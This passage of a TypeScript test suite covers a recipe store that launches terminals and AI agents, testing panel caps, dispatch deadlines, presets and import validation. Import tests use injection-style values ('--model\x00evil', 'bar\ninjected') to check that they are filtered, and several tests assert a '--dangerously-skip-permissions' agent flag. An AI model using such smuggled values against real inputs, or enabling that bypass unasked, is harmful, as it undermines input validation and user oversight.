        let callIndex = 0;
        addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));

        const ambientIds = Array.from({ length: 18 }, (_, i) => `ambient-${i}`);
        panelStoreState.panelIds = ambientIds;
        panelStoreState.panelsById = Object.fromEntries(
          ambientIds.map((id) => [id, { location: "grid" }])
        );

        const recipe = tenTerminalRecipe();
        useRecipeStore.setState({
          recipes: [recipe],
          isLoading: false,
          currentProjectId: "project-1",
        });

        await useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
            hostApprovedRecipeRun: approvalFor(recipe),
          });

        expect(requestConfirmationSpy).toHaveBeenCalledWith(
          expect.objectContaining({
            currentCount: 18,
            allowedCount: 10,
            source: { kind: "recipe", name: recipe.name },
          })
        );
      } finally {
        usePanelLimitStore.setState({ requestConfirmation: previousRequestConfirmation });
      }
    });

    it("does not lift the cap for an approval carrying no agent dispatch source", async () => {
      // The two halves are independent: the cap keys on dispatchSource, and the
      // approval only sizes it. A user run was never capped and must not start
      // reading an approval record to decide how many terminals it may open.
      let callIndex = 0;
      addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));

      useRecipeStore.setState({
        recipes: [tenTerminalRecipe()],
        isLoading: false,
        currentProjectId: "project-1",
      });

      const results = await useRecipeStore
        .getState()
        .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
          dispatchSource: "user",
          hostApprovedRecipeRun: approvalFor(tenTerminalRecipe(), 2),
        });

      expect(addTerminalMock).toHaveBeenCalledTimes(10);
      expect(results.failed).toHaveLength(0);
    });

    it("still reaches the panel-limit prompt when the ambient count is high (#12263)", async () => {
      // Pins the behaviour the removed comment denied. The agent cap bounds the
      // BATCH, never `currentCount` — the workspace's ambient panel count —
      // so preflightSpawnBatchLimit prompts on 18 + 3 = 21 > 20 for a run the
      // cap has already trimmed to three. The prompt is bounded by the
      // dispatch deadline instead (#15648, tested beside this).
      const requestConfirmationSpy = vi.fn().mockResolvedValue(true);
      const previousRequestConfirmation = usePanelLimitStore.getState().requestConfirmation;
      usePanelLimitStore.setState({ requestConfirmation: requestConfirmationSpy });
      try {
        let callIndex = 0;
        addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));

        const ambientIds = Array.from({ length: 18 }, (_, i) => `ambient-${i}`);
        panelStoreState.panelIds = ambientIds;
        panelStoreState.panelsById = Object.fromEntries(
          ambientIds.map((id) => [id, { location: "grid" }])
        );

        useRecipeStore.setState({
          recipes: [tenTerminalRecipe()],
          isLoading: false,
          currentProjectId: "project-1",
        });

        const results = await useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
          });

        // The cap trimmed the batch to three, and the prompt fired anyway.
        expect(requestConfirmationSpy).toHaveBeenCalledWith(
          expect.objectContaining({ currentCount: 18, allowedCount: 3 })
        );
        expect(results.spawned).toHaveLength(3);
      } finally {
        usePanelLimitStore.setState({ requestConfirmation: previousRequestConfirmation });
      }
    });

    it("records a panel-limit decline as the user's answer, not the limit refusing", async () => {
      const requestConfirmationSpy = vi.fn().mockResolvedValue(false);
      const previousRequestConfirmation = usePanelLimitStore.getState().requestConfirmation;
      usePanelLimitStore.setState({ requestConfirmation: requestConfirmationSpy });
      try {
        const ambientIds = Array.from({ length: 18 }, (_, i) => `ambient-${i}`);
        panelStoreState.panelIds = ambientIds;
        panelStoreState.panelsById = Object.fromEntries(
          ambientIds.map((id) => [id, { location: "grid" }])
        );
        useRecipeStore.setState({
          recipes: [tenTerminalRecipe()],
          isLoading: false,
          currentProjectId: "project-1",
        });

        const results = await useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1");

        expect(addTerminalMock).not.toHaveBeenCalled();
        expect(results.failed).toHaveLength(10);
        expect(results.failed.every((f) => f.error === PANEL_LIMIT_DECLINED_REASON)).toBe(true);
      } finally {
        usePanelLimitStore.setState({ requestConfirmation: previousRequestConfirmation });
      }
    });

    describe("panel-limit confirm behind an agent dispatch deadline (#15648)", () => {
      afterEach(() => {
        usePanelLimitStore.getState().resolveConfirmation(false);
        vi.useRealTimers();
      });

      function seedAmbientPanels(count: number) {
        const ids = Array.from({ length: count }, (_, i) => `ambient-${i}`);
        panelStoreState.panelIds = ids;
        panelStoreState.panelsById = Object.fromEntries(
          ids.map((id) => [id, { location: "grid" }])
        );
      }

      function seedRecipe() {
        let callIndex = 0;
        addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));
        useRecipeStore.setState({
          recipes: [tenTerminalRecipe()],
          isLoading: false,
          currentProjectId: "project-1",
        });
      }

      it("starts nothing when the person says yes after the dispatch deadline passed", async () => {
        vi.useFakeTimers();
        seedAmbientPanels(18);
        seedRecipe();

        // The issue's path: the host's recipe preview was approved first.
        const run = useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
            hostApprovedRecipeRun: approvalFor(tenTerminalRecipe()),
            dispatchDeadlineAt: Date.now() + 30_000,
          });
        await vi.advanceTimersByTimeAsync(0);
        const pending = usePanelLimitStore.getState().pendingConfirm;
        expect(pending?.request).toMatchObject({ currentCount: 18, allowedCount: 10 });

        await vi.advanceTimersByTimeAsync(30_000);
        // The late click: on the dialog as it was shown, and through the store.
        pending!.resolve(true);
        usePanelLimitStore.getState().resolveConfirmation(true);
        const results = await run;

        expect(addTerminalMock).not.toHaveBeenCalled();
        expect(beginSpawnBatchMock).not.toHaveBeenCalled();
        expect(results.spawned).toHaveLength(0);
        expect(
          results.failed.filter((f) => f.error === PANEL_LIMIT_CONFIRM_EXPIRED_REASON)
        ).toHaveLength(10);
        expect(usePanelLimitStore.getState().pendingConfirm).toBeNull();
        // Nothing held for the run: other runs see the capacity again.
        expect(getPanelSlotReservations().unclaimed).toBe(0);
      });

      it("opens the batch when the person says yes inside the deadline", async () => {
        vi.useFakeTimers();
        seedAmbientPanels(18);
        seedRecipe();

        const run = useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
            dispatchDeadlineAt: Date.now() + 30_000,
          });
        await vi.advanceTimersByTimeAsync(10_000);
        usePanelLimitStore.getState().resolveConfirmation(true);
        const results = await run;

        expect(addTerminalMock).toHaveBeenCalledTimes(3);
        expect(results.spawned.map((s) => s.index)).toEqual([0, 1, 2]);
        expect(getPanelSlotReservations().unclaimed).toBe(0);
      });

      it("asks nobody and starts nothing once the deadline has already passed", async () => {
        vi.useFakeTimers();
        // Enough open that the gate would otherwise ask.
        seedAmbientPanels(18);
        seedRecipe();

        const results = await useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
            dispatchDeadlineAt: Date.now() - 1,
          });

        expect(usePanelLimitStore.getState().pendingConfirm).toBeNull();
        expect(addTerminalMock).not.toHaveBeenCalled();
        expect(
          results.failed.filter((f) => f.error === RECIPE_DISPATCH_EXPIRED_REASON)
        ).toHaveLength(3);
      });

      it("drops an agent step whose CLI lookup outlasts the deadline", async () => {
        vi.useFakeTimers();
        let callIndex = 0;
        addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));
        refreshCliAvailabilityMock.mockImplementation(
          () => new Promise<void>((resolve) => setTimeout(resolve, 40_000))
        );
        useRecipeStore.setState({
          recipes: [
            {
              id: "recipe-mixed",
              name: "Mixed",
              projectId: "project-1",
              terminals: [
                { type: "terminal", title: "Shell", command: "npm test", env: {} },
                { type: "claude", title: "Agent", env: {} },
              ],
              createdAt: Date.now(),
            },
          ],
          isLoading: false,
          currentProjectId: "project-1",
        });

        const run = useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-mixed", "/tmp/worktree", "worktree-1", undefined, {
            dispatchSource: "agent",
            dispatchDeadlineAt: Date.now() + 30_000,
          });
        await vi.advanceTimersByTimeAsync(40_000);
        const results = await run;

        expect(addTerminalMock).toHaveBeenCalledTimes(1);
        expect(addTerminalMock).not.toHaveBeenCalledWith(
          expect.objectContaining({ launchAgentId: "claude" })
        );
        expect(results.failed).toEqual([{ index: 1, error: RECIPE_DISPATCH_EXPIRED_REASON }]);
        expect(getPanelSlotReservations().unclaimed).toBe(0);
      });

      it("keeps waiting on the person for a user-started run, however long they take", async () => {
        vi.useFakeTimers();
        seedAmbientPanels(18);
        seedRecipe();

        const run = useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1");
        await vi.advanceTimersByTimeAsync(0);
        expect(usePanelLimitStore.getState().pendingConfirm?.request).toMatchObject({
          currentCount: 18,
          allowedCount: 10,
        });

        await vi.advanceTimersByTimeAsync(10 * 60_000);
        expect(usePanelLimitStore.getState().pendingConfirm).not.toBeNull();
        usePanelLimitStore.getState().resolveConfirmation(true);
        const results = await run;

        expect(addTerminalMock).toHaveBeenCalledTimes(10);
        expect(results.spawned).toHaveLength(10);
        expect(results.failed).toHaveLength(0);
      });
    });

    it("spawns all terminals for an agent run at exactly the cap", async () => {
      let callIndex = 0;
      addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));

      useRecipeStore.setState({
        recipes: [
          {
            id: "recipe-1",
            name: "Three Terminals",
            projectId: "project-1",
            terminals: Array.from({ length: 3 }, (_, i) => ({
              type: "terminal" as const,
              title: `Shell ${i}`,
              command: "echo",
              env: {},
            })),
            createdAt: Date.now(),
          },
        ],
        isLoading: false,
        currentProjectId: "project-1",
      });

      const results = await useRecipeStore
        .getState()
        .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1", undefined, {
          dispatchSource: "agent",
        });

      expect(addTerminalMock).toHaveBeenCalledTimes(3);
      expect(results.spawned).toHaveLength(3);
      expect(results.failed).toHaveLength(0);
    });

    it("persists agentLaunchFlags so resume keeps dangerous flag and recipe args (#9650)", async () => {
      getAgentSettingsMock.mockResolvedValue({ agents: { claude: { dangerousEnabled: true } } });
      addTerminalMock.mockResolvedValue("terminal-1");

      useRecipeStore.setState({
        recipes: [
          {
            id: "recipe-1",
            name: "Agent Recipe",
            projectId: "project-1",
            terminals: [
              {
                type: "claude",
                title: "Claude",
                args: "--recipe-arg value",
                agentModelId: "sonnet",
                env: {},
              },
            ],
            createdAt: Date.now(),
          },
        ],
        isLoading: false,
        currentProjectId: "project-1",
      });

      await useRecipeStore
        .getState()
        .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1");

      const call = addTerminalMock.mock.calls[0]?.[0] as {
        command?: string;
        agentLaunchFlags?: string[];
        agentModelId?: string;
      };
      expect(call.agentLaunchFlags).toEqual(
        expect.arrayContaining(["--dangerously-skip-permissions", "--recipe-arg", "value"])
      );
      expect(call.agentModelId).toBe("sonnet");
      // The initial command must also carry the model — without it the first run
      // uses the default model and only restart (which replays the flags) fixes it.
      expect(call.command).toContain("--model sonnet");
    });

    it("emits no blank flag tokens when an agent terminal has no recipe args (#9650)", async () => {
      getAgentSettingsMock.mockResolvedValue({ agents: { claude: { dangerousEnabled: true } } });
      addTerminalMock.mockResolvedValue("terminal-1");

      useRecipeStore.setState({
        recipes: [
          {
            id: "recipe-1",
            name: "Agent Recipe",
            projectId: "project-1",
            terminals: [{ type: "claude", title: "Claude", env: {} }],
            createdAt: Date.now(),
          },
        ],
        isLoading: false,
        currentProjectId: "project-1",
      });

      await useRecipeStore
        .getState()
        .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1");

      const call = addTerminalMock.mock.calls[0]?.[0] as { agentLaunchFlags?: string[] };
      expect(call.agentLaunchFlags).toEqual(
        expect.arrayContaining(["--dangerously-skip-permissions"])
      );
      expect(call.agentLaunchFlags?.every((f) => f.trim().length > 0)).toBe(true);
    });

    it("launches and persists a quoted spaced recipe argument as one argv entry (#15637)", async () => {
      getAgentSettingsMock.mockResolvedValue({
        agents: {
          claude: { dangerousEnabled: true, customFlags: `--add-dir "/Users/me/My Project"` },
        },
      });
      addTerminalMock.mockResolvedValue("terminal-1");

      useRecipeStore.setState({
        recipes: [
          {
            id: "recipe-1",
            name: "Agent Recipe",
            projectId: "project-1",
            terminals: [
              {
                type: "claude",
                title: "Claude",
                args: `--config "/tmp/project with spaces/config.json"`,
                env: {},
              },
            ],
            createdAt: Date.now(),
          },
        ],
        isLoading: false,
        currentProjectId: "project-1",
      });

      await useRecipeStore
        .getState()
        .runRecipeWithResults("recipe-1", "/tmp/worktree", "worktree-1");

      const call = addTerminalMock.mock.calls[0]?.[0] as {
        command?: string;
        agentLaunchFlags?: string[];
      };
      expect(call.agentLaunchFlags).toEqual([
        "--config",
        "/tmp/project with spaces/config.json",
        "--dangerously-skip-permissions",
        "--add-dir",
        "/Users/me/My Project",
      ]);
      expect(stripAssignedSessionIdArgs(call.command ?? "", "claude")).toBe(
        buildLaunchCommandFromFlags("claude", "claude", call.agentLaunchFlags!)
      );
    });

    describe("preset resolution (#10722)", () => {
      type AgentSpawnCall = {
        command?: string;
        env?: Record<string, string>;
        agentLaunchFlags?: string[];
        agentPresetId?: string;
        agentPresetColor?: string;
      };

      const runSingleAgentRecipe = async (
        terminal: Record<string, unknown>,
        worktreeId = "worktree-1"
      ): Promise<AgentSpawnCall> => {
        addTerminalMock.mockResolvedValue("terminal-1");
        useRecipeStore.setState({
          recipes: [
            {
              id: "recipe-1",
              name: "Agent Recipe",
              projectId: "project-1",
              terminals: [terminal as never],
              createdAt: Date.now(),
            },
          ],
          isLoading: false,
          currentProjectId: "project-1",
        });
        await useRecipeStore
          .getState()
          .runRecipeWithResults("recipe-1", "/tmp/worktree", worktreeId);
        return addTerminalMock.mock.calls[0]?.[0] as AgentSpawnCall;
      };

      it("folds the agent-wide default preset's args and env into the launch", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "fast",
              customPresets: [
                { id: "fast", name: "Fast", args: ["--fast"], env: { PRESET_KEY: "preset" } },
              ],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--fast");
        expect(call.env).toMatchObject({ PRESET_KEY: "preset" });
        expect(call.agentPresetId).toBe("fast");
        expect(call.agentLaunchFlags).toEqual(expect.arrayContaining(["--fast"]));
      });

      it("prefers the worktree-scoped preset over the agent-wide default", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "fast",
              worktreePresets: { "worktree-1": "careful" },
              customPresets: [
                { id: "fast", name: "Fast", args: ["--fast"] },
                { id: "careful", name: "Careful", args: ["--careful"], color: "#abcdef" },
              ],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--careful");
        expect(call.command).not.toContain("--fast");
        expect(call.agentPresetId).toBe("careful");
        expect(call.agentPresetColor).toBe("#abcdef");
        // Restart/resume must reproduce the scoped preset, so its args have to
        // land in the persisted launch flags too — not just the live command.
        expect(call.agentLaunchFlags).toEqual(expect.arrayContaining(["--careful"]));
      });

      it("launches a multi-word preset element as one argument, as its launch flags replay it (#15638)", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "prompted",
              customPresets: [
                { id: "prompted", name: "Prompted", args: ["--system-prompt", "two words"] },
              ],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--system-prompt 'two words'");
        expect(call.agentLaunchFlags).toEqual(["--system-prompt", "two words"]);
        expect(stripAssignedSessionIdArgs(call.command ?? "", "claude")).toBe(
          buildLaunchCommandFromFlags("claude", "claude", call.agentLaunchFlags!)
        );
      });

      it("launches the bare agent where the worktree saved Agent default (#15054)", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "fast",
              worktreePresets: { "worktree-1": null },
              customPresets: [{ id: "fast", name: "Fast", args: ["--fast"] }],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).not.toContain("--fast");
        expect(call.agentPresetId).toBeUndefined();
      });

      it("lets recipe-defined env win over preset env on key conflicts", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "fast",
              customPresets: [
                {
                  id: "fast",
                  name: "Fast",
                  env: { SHARED: "from-preset", PRESET_ONLY: "preset" },
                },
              ],
            },
          },
        });

        const call = await runSingleAgentRecipe({
          type: "claude",
          title: "Claude",
          env: { SHARED: "from-recipe" },
        });

        expect(call.env).toMatchObject({ SHARED: "from-recipe", PRESET_ONLY: "preset" });
      });

      it("applies preset behavioral overrides to the generated command", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "danger",
              customPresets: [
                { id: "danger", name: "Danger", dangerousMode: "on", customFlags: "--verbose" },
              ],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--dangerously-skip-permissions");
        expect(call.command).toContain("--verbose");
        // effectiveEntry (not the raw entry) must reach buildAgentLaunchFlags so
        // the bypass override survives a restart.
        expect(call.agentLaunchFlags).toEqual(
          expect.arrayContaining(["--dangerously-skip-permissions"])
        );
      });

      it("falls back to the agent-wide default when the worktree preset is stale", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: {
            claude: {
              presetId: "fast",
              worktreePresets: { "worktree-1": "deleted" },
              customPresets: [{ id: "fast", name: "Fast", args: ["--fast"] }],
            },
          },
        });

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--fast");
        expect(call.agentPresetId).toBe("fast");
      });

      it("resolves presets discovered from the CCR source", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: { claude: { presetId: "ccr-preset" } },
        });
        ccrPresetsState.ccrPresetsByAgent = {
          claude: [{ id: "ccr-preset", name: "CCR", args: ["--ccr"] }],
        };

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--ccr");
        expect(call.agentPresetId).toBe("ccr-preset");
      });

      it("resolves presets shared via the project source", async () => {
        getAgentSettingsMock.mockResolvedValue({
          agents: { claude: { presetId: "project-preset" } },
        });
        projectPresetsState.presetsByAgent = {
          claude: [{ id: "project-preset", name: "Project", args: ["--project"] }],
        };

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).toContain("--project");
        expect(call.agentPresetId).toBe("project-preset");
      });

      it("does not auto-apply a CCR/registry default when no preset is selected", async () => {
        // Boundary of the #10722 fix: recipe launches honor an explicitly
        // selected preset (agent-level or worktree-scoped) but, unlike manual
        // launches, deliberately do not auto-select a registry/CCR default when
        // the user never picked one — recipe launches stay conservative and
        // never apply a preset the user didn't choose.
        getAgentSettingsMock.mockResolvedValue({ agents: { claude: {} } });
        ccrPresetsState.ccrPresetsByAgent = {
          claude: [{ id: "ccr-default", name: "CCR Default", args: ["--ccr"] }],
        };

        const call = await runSingleAgentRecipe({ type: "claude", title: "Claude", env: {} });

        expect(call.command).not.toContain("--ccr");
        expect(call.agentPresetId).toBeUndefined();
      });

      it("does not attach preset metadata to non-agent terminals", async () => {
        getAgentSettingsMock.mockResolvedValue({ agents: {} });

        const call = await runSingleAgentRecipe({
          type: "terminal",
          title: "Shell",
          command: "npm test",
          env: {},
        });

        expect(call.agentPresetId).toBeUndefined();
        expect(call.agentPresetColor).toBeUndefined();
      });
    });
  });

  describe("import that would drop terminals (#15044)", () => {
    const mixed = JSON.stringify({
      name: "Mixed",
      terminals: [
        { type: "terminal", command: "npm test" },
        { type: "acme-agent", title: "Plugin agent", command: "whoami" },
        { type: "claude" },
      ],
    });

    it.each([
      ["project", "project-1", undefined],
      ["global", undefined, undefined],
      ["project", "project-1", {}],
      ["global", undefined, { allowDroppedTerminals: false }],
    ])(
      "saves nothing to the %s tier and says which terminals would go (options %j)",
      async (_, projectId, options) => {
        const error = await useRecipeStore
          .getState()
          .importRecipe(projectId, mixed, options)
          .catch((err: unknown) => err);

        expect(error).toBeInstanceOf(RecipeImportDropsTerminalsError);
        const refusal = error as RecipeImportDropsTerminalsError;
        expect(refusal.acceptedCount).toBe(2);
        expect(refusal.rejected).toEqual([
          {
            index: 1,
            title: "Plugin agent",
            rejection: { kind: "unsupported-type", type: "acme-agent" },
          },
        ]);
        expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
        expect(globalAddRecipeMock).not.toHaveBeenCalled();
        expect(useRecipeStore.getState().recipes).toHaveLength(0);
      }
    );

    it("refuses a recipe with no valid terminals even when told to import the rest", async () => {
      const input = JSON.stringify({
        name: "Nothing left",
        terminals: [{ type: "acme-agent" }, { type: "terminal", command: "a\nb" }],
      });

      const error = await useRecipeStore
        .getState()
        .importRecipe("project-1", input, { allowDroppedTerminals: true })
        .catch((err: unknown) => err);

      expect(error).toBeInstanceOf(RecipeImportDropsTerminalsError);
      expect((error as RecipeImportDropsTerminalsError).acceptedCount).toBe(0);
      expect((error as RecipeImportDropsTerminalsError).rejected.map((r) => r.index)).toEqual([
        0, 1,
      ]);
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
    });

    it.each([undefined, { allowDroppedTerminals: true }])(
      "refuses plugin-only content outright rather than offering the rest (options %j)",
      async (options) => {
        const input = JSON.stringify({
          name: "Plugin copy",
          terminals: [
            { type: "terminal", command: "ok" },
            { type: "plugin-panel", panelKindId: "acme.board" },
          ],
        });

        const error = await useRecipeStore
          .getState()
          .importRecipe("project-1", input, options)
          .catch((err: unknown) => err);

        expect(error).not.toBeInstanceOf(RecipeImportDropsTerminalsError);
        expect((error as Error).message).toMatch(/only work in the plugin's own recipe/);
        expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      }
    );

    it("imports a recipe whose every terminal is valid without being told to", async () => {
      const input = JSON.stringify({
        name: "Clean",
        terminals: [{ type: "terminal", command: "npm test" }, { type: "claude" }],
      });

      await useRecipeStore.getState().importRecipe("project-1", input);

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      expect(useRecipeStore.getState().recipes[0]?.terminals).toHaveLength(2);
    });
  });

  it("imports the valid terminals once told to drop the others", async () => {
    const input = JSON.stringify({
      name: "Mixed",
      terminals: [
        { type: "terminal", command: "npm test" },
        { type: "invalid-type", command: "whoami" },
      ],
    });

    await useRecipeStore
      .getState()
      .importRecipe("project-1", input, { allowDroppedTerminals: true });

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals).toHaveLength(1);
    expect(recipe?.terminals[0]?.type).toBe("terminal");
  });

  it("drops args on non-agent terminals during import", async () => {
    const input = JSON.stringify({
      name: "Terminal Args",
      terminals: [
        { type: "terminal", command: "npm test", args: "--model sonnet" },
        { type: "dev-preview", args: "--flag" },
      ],
    });

    await useRecipeStore.getState().importRecipe("project-1", input);

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals[0]?.args).toBeUndefined();
    expect(recipe?.terminals[1]?.args).toBeUndefined();
  });

  it("filters out terminals with control characters in args", async () => {
    const input = JSON.stringify({
      name: "Bad Args",
      terminals: [
        { type: "claude", args: "--model\x00evil" },
        { type: "claude", args: "--model sonnet" },
      ],
    });

    await expect(useRecipeStore.getState().importRecipe("project-1", input)).rejects.toThrow(
      RecipeImportDropsTerminalsError
    );
    await useRecipeStore
      .getState()
      .importRecipe("project-1", input, { allowDroppedTerminals: true });

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals).toHaveLength(1);
    expect(recipe?.terminals[0]?.args).toBe("--model sonnet");
  });

  it("filters out terminals with non-string args", async () => {
    const input = JSON.stringify({
      name: "Array Args",
      terminals: [
        { type: "claude", args: ["--model", "sonnet"] },
        { type: "claude", args: "--valid" },
      ],
    });

    await expect(useRecipeStore.getState().importRecipe("project-1", input)).rejects.toThrow(
      RecipeImportDropsTerminalsError
    );
    await useRecipeStore
      .getState()
      .importRecipe("project-1", input, { allowDroppedTerminals: true });

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals).toHaveLength(1);
    expect(recipe?.terminals[0]?.args).toBe("--valid");
  });

  it("normalizes empty args to undefined on import", async () => {
    const input = JSON.stringify({
      name: "Empty Args",
      terminals: [{ type: "claude", args: "   " }],
    });

    await useRecipeStore.getState().importRecipe("project-1", input);

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals[0]?.args).toBeUndefined();
  });

  it("filters out terminals with control characters in env values on import", async () => {
    const input = JSON.stringify({
      name: "Env Injected",
      terminals: [
        { type: "terminal", command: "ok", env: { FOO: "bar\ninjected" } },
        { type: "terminal", command: "ok", env: { FOO: "bar" } },
      ],
    });

    await expect(useRecipeStore.getState().importRecipe("project-1", input)).rejects.toThrow(
      RecipeImportDropsTerminalsError
    );
    await useRecipeStore
      .getState()
      .importRecipe("project-1", input, { allowDroppedTerminals: true });

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe?.terminals).toHaveLength(1);
    expect(recipe?.terminals[0]?.env).toEqual({ FOO: "bar" });
  });

  it("sanitizes args on update — keeps for agent, drops for non-agent", async () => {
    useRecipeStore.setState({ currentProjectId: "project-1" });
    await useRecipeStore
      .getState()
      .createRecipe(
        "project-1",
        "Recipe",
        undefined,
        [{ type: "terminal", title: "Shell", command: "npm test", env: {} }],
        false
      );

    const recipeId = useRecipeStore.getState().recipes[0]?.id;
    expect(recipeId).toBeTruthy();

    updateInRepoRecipeMock.mockClear();
    await useRecipeStore.getState().updateRecipe(recipeId!, {
      terminals: [
        { type: "claude", title: "Agent", args: "--model opus", env: {} },
        { type: "terminal", title: "Shell", command: "bash", args: "--model opus", env: {} },
      ],
    });

    const updated = useRecipeStore.getState().recipes[0];
    expect(updated?.terminals[0]?.args).toBe("--model opus");
    expect(updated?.terminals[1]?.args).toBeUndefined();
  });

  it("saves When done on agent steps only, and keep as no setting (#16172)", async () => {
    useRecipeStore.setState({ currentProjectId: "project-1" });
    await useRecipeStore.getState().createRecipe(
      "project-1",
      "Recipe",
      undefined,
      [
        { type: "claude", initialPrompt: "Review", whenDone: "background", env: {} },
        { type: "terminal", command: "npm test", whenDone: "close", env: {} },
        { type: "codex", whenDone: "keep" as never, env: {} },
      ],
      false
    );

    const saved = useRecipeStore.getState().recipes[0]?.terminals ?? [];
    expect(saved.map((t) => t.whenDone)).toEqual(["background", undefined, undefined]);
    const written = updateInRepoRecipeMock.mock.calls.at(-1)?.[1] as TerminalRecipe;
    expect(
      JSON.parse(JSON.stringify(written.terminals)).map((t: object) => "whenDone" in t)
    ).toEqual([true, false, false]);
  });

  describe("global recipes", () => {
    it("loadRecipes fetches from both global and project sources", async () => {
      const globalRecipe = {
        id: "global-1",
        name: "Global Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 1000,
      };
      const projectRecipe = {
        id: "project-recipe-1",
        name: "Project Recipe",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 2000,
      };

      globalGetRecipesMock.mockResolvedValueOnce([globalRecipe]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });

      await useRecipeStore.getState().loadRecipes("project-1");

      const state = useRecipeStore.getState();
      expect(state.globalRecipes).toHaveLength(1);
      expect(state.projectRecipes).toHaveLength(1);
      expect(state.recipes).toHaveLength(2);
      // Global first, then project
      expect(state.recipes[0]?.id).toBe("global-1");
      expect(state.recipes[1]?.id).toBe("project-recipe-1");
    });

    it("createRecipe with undefined projectId routes to globalRecipesClient", async () => {
      await useRecipeStore
        .getState()
        .createRecipe(
          undefined,
          "Global Recipe",
          undefined,
          [{ type: "terminal", title: "Shell", command: "npm test", env: {} }],
          false
        );

      expect(globalAddRecipeMock).toHaveBeenCalledTimes(1);
      expect(addRecipeMock).not.toHaveBeenCalled();

      const recipe = globalAddRecipeMock.mock.calls[0]?.[0];
      expect(recipe.projectId).toBeUndefined();
      expect(recipe.worktreeId).toBeUndefined();

      const state = useRecipeStore.getState();
      expect(state.globalRecipes).toHaveLength(1);
      expect(state.recipes).toHaveLength(1);
    });

    it("createRecipe with projectId routes to in-repo storage", async () => {
      await useRecipeStore
        .getState()
        .createRecipe(
          "project-1",
          "Project Recipe",
          "wt-1",
          [{ type: "terminal", title: "Shell", command: "npm test", env: {} }],
          false
        );

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      expect(addRecipeMock).not.toHaveBeenCalled();
      expect(globalAddRecipeMock).not.toHaveBeenCalled();

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.recipes).toHaveLength(1);
      expect(state.recipes[0]?.scope).toBe("inrepo");
      expect(state.recipes[0]?.id).toMatch(/^recipe-/);
    });

    it("updateRecipe routes global recipes to globalRecipesClient", async () => {
      useRecipeStore.setState({
        globalRecipes: [
          {
            id: "global-1",
            name: "Global",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        projectRecipes: [],
        recipes: [
          {
            id: "global-1",
            name: "Global",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("global-1", { name: "Updated Global" });

      expect(globalUpdateRecipeMock).toHaveBeenCalledTimes(1);
      expect(updateRecipeMock).not.toHaveBeenCalled();
    });

    it("deleteRecipe routes global recipes to globalRecipesClient", async () => {
      useRecipeStore.setState({
        globalRecipes: [
          {
            id: "global-1",
            name: "Global",
